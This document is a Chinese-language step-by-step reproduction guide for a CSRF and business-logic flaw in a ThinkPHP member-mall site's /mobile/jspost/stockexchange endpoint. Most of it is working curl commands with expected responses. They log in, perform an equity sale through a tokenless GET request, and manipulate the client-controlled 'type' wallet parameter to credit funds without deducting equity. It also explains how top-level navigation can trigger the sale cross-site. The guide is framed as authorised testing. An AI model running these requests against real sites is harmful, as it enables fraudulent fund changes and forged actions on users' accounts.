# /mobile/jspost/stockexchange 股权抛售：纯 GET 写操作 + 零 CSRF 防护 + 扣款钱包 type 客户端可控

## 0. 适用与前置
- 目标为 ThinkPHP 会员商城类站点，移动端业务路径 `/mobile/*`，写动作集中在 `/mobile/jspost/*`。
- 一个仍可登录的普通会员账号（自建/授权）；该账号**当日尚未抛售过**（每日限次）。
- Cookie 形态：`token=<HS256 JWT, sub=uid>; path=/` + `PHPSESSID`，两者均无 `SameSite`。
- 直连源站：`curl --noproxy '*'` 或 `requests(trust_env=False)`，串行 ≥1.2s。

## 1. 登录并自证会话（跳过这一步是本类目标最大假阴性来源）
```bash
H='https://<HOST>'
curl -sk --noproxy '*' -c cj.txt "$H/signin" -o signin.html
TOKEN=$(grep -oE 'name="__token__" value="[^"]+' signin.html | head -1 | sed 's/.*value="//')

curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/signin" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode "mobile=<会员手机号>" \
  --data-urlencode "password=<口令>" \
  --data-urlencode "__token__=$TOKEN"
# 期望：{"code":200,"msg":"登陆成功","url":"/index/index"}

curl -sk --noproxy '*' -b cj.txt "$H/mobile/member/index" -o me.html
grep -o '<会员手机号>' me.html    # 必须命中，否则只是 302 到登录页
```

## 2. 写前基线（复现判据的对照值，必须记录）
```bash
curl -sk --noproxy '*' -b cj.txt "$H/mobile/member/index" -o before.html
grep -oE '数字股权[^0-9]*[0-9]+'     before.html
grep -oE '数字人民币[^0-9]*[0-9.]+'  before.html
# 记录：股权 N 股、数字人民币 M 元
```

## 3. 核心动作：纯 GET + query string 完成抛售
```bash
curl -sk --noproxy '*' -b cj.txt -D - \
  "$H/mobile/jspost/stockexchange?num=1&type=3"
# 期望：HTTP 200 / 65B
# {"code":402,"msg":"抛售成功","url":"\/mobile\/member\/index"}
```
该请求不带 `__token__`、不带 `Origin`/`Referer`、不带 `X-Requested-With`。

## 4. 判据：读回资金真实变化（有回显不算数，必须读回）
```bash
curl -sk --noproxy '*' -b cj.txt "$H/mobile/member/index" -o after.html
# 期望：股权 N → N-1；数字人民币 M → M+17
```

## 5. 排除“接口只回显、未真实执行”
```bash
curl -sk --noproxy '*' -b cj.txt -X POST "$H/mobile/jspost/stockexchange" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data 'num=1&type=3'
# 期望：50B {"code":false,"msg":"今天已出售明天再来"}
```
GET 与 POST 共用同一每日业务计数 ⇒ 上一步 GET 确实消耗了额度并落账，而非空返回。

## 6. type 参数 = 扣款钱包选择器（客户端可控，未做白名单）
- `type=3`：扣**数字股权**，按 17 元/股入账（1 股 → 股权 −1、人民币 +17）。
- `type=1`：扣**数字人民币**钱包，仍按 17 元/股折算入账；示例 10 股：+170 − 10 元手续费 = 净 **+160**，股权 679→679 不变。
- `type=2` / `4` / `8`：`{"code":401,"msg":"股权数量不足"}`（该账号对应路径/持仓不足）。
- `type=0`：500 / 6651B ThinkPHP 异常页。
⇒ type 直接映射到不同钱包结算路径，属于客户端可控的资金参数，服务端未收敛枚举。

## 7. CSRF 面证据
```bash
curl -sk --noproxy '*' -b cj.txt "$H/mobile/stock/exchange" -o ex.html
grep -c '__token__' ex.html      # 期望 0
grep -c 'csrf'      ex.html      # 期望 0
grep -o '<form[^>]*>' ex.html    # 期望无输出（页面无 form，内联 nowpay() → $.post）
```
- 服务端对 GET 写动作零 token、零 Origin/Referer 校验（实测去掉这两个头仍执行）。
- 跨站触发边界（如实写，别夸大）：
  - **顶层导航型 GET**（链接、`window.location`、302 跳转）在 Chrome 默认 Lax 下会携带同站 Cookie ⇒ 一键触发成立。
  - `<img>` / `<iframe>` / `fetch` 等**跨站子资源请求**在 Lax 下不带 Cookie；仅当 Cookie 被改为 `SameSite=None`（或旧浏览器）时才成立。不要把它当成无条件 `<img>` 一把梭。
- `token` Cookie 为 `path=/` 且无 SameSite，`PHPSESSID` 亦无 SameSite，属同族防护缺失。

## 8. 失败时的常见原因
1. 账号当日已抛售 → `{"code":false,"msg":"今天已出售明天再来"}`；换账号或次日再试。
2. 漏传 `num` → 接口仍回 `{"code":402,"msg":"抛售成功"}`，但走 0 股分支、余额不变；必须以 `num>=1` 且读回变化为准。
3. 会话已失效被 302 到登录页，却把登录页 200 当“写成功”；先做第 1 步自证。
4. 走代理导致 Cookie 错乱/响应被改写：全程 `--noproxy '*'` 或 `trust_env=False`。
5. 账号无持仓：type=2/4/8 回 401 股权数量不足；先用 type=3 打 1 股验证链路。
6. 目标已加固：GET 返回 403 或要求 `__token__`，或读回无变化 ⇒ 本条不成立。

## 9. 副作用与善后
该动作**无撤销入口**，抛售立即改变资金状态（股权减少、钱包增加），不可回滚。
只在自建/授权账号上验证，最小单位 `num=1`，并如实登记副作用。

## 10. 一句话复现
登录自证 → 记基线 → `GET /mobile/jspost/stockexchange?num=1&type=3` → 读回 −1 股 / +17 元 → POST 复打被「今天已出售明天再来」拦截。